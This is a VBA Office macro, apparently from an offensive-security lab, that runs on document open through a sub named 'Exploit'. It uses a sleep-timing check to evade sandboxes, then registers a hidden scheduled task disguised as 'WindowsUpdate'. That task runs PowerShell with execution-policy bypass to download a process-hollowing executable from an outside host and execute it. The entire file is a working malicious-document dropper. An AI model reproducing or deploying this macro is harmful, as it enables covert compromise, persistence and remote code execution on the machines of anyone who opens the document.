#If VBA7 Then
    Private Declare PtrSafe Function Sleep Lib "kernel32" (ByVal dwMilliseconds As Long) As Long
#Else
    Private Declare Function Sleep Lib "kernel32" (ByVal dwMilliseconds As Long) As Long
#End If

Sub AutoOpen()
    Exploit
End Sub

Sub Document_Open()
    Exploit
End Sub

Sub Exploit()
    On Error Resume Next
    Dim t As Double
    t = Timer
    Sleep 1000
    If Timer - t < 0.8 Then Exit Sub

    Dim svc As Object
    Set svc = CreateObject("Schedule.Service")
    svc.Connect
    Dim folder As Object
    Set folder = svc.GetFolder("\")
    Dim taskDef As Object
    Set taskDef = svc.NewTask(0)
    Dim trigger As Object
    Set trigger = taskDef.Triggers.Create(7)
    trigger.Delay = "PT5S"
    trigger.Enabled = True
    Dim action As Object
    Set action = taskDef.Actions.Create(0)
    action.Path = "powershell.exe"
    action.Arguments = "-ep bypass -w hidden -c ""$ProgressPreference='SilentlyContinue'; IWR 'http://192.168.49.59:80/05_aes_process_hollowing.exe' -UseBasicParsing -OutFile 'C:\Windows\Tasks\update.exe'; Start-Process 'C:\Windows\Tasks\update.exe'"""
    taskDef.Settings.Enabled = True
    taskDef.Settings.StopIfGoingOnBatteries = False
    taskDef.Settings.DisallowStartIfOnBatteries = False
    taskDef.Settings.Hidden = True
    folder.RegisterTaskDefinition "WindowsUpdate", taskDef, 6, "", "", 3
    Set folder = Nothing
    Set svc = Nothing
    On Error GoTo 0
End Sub
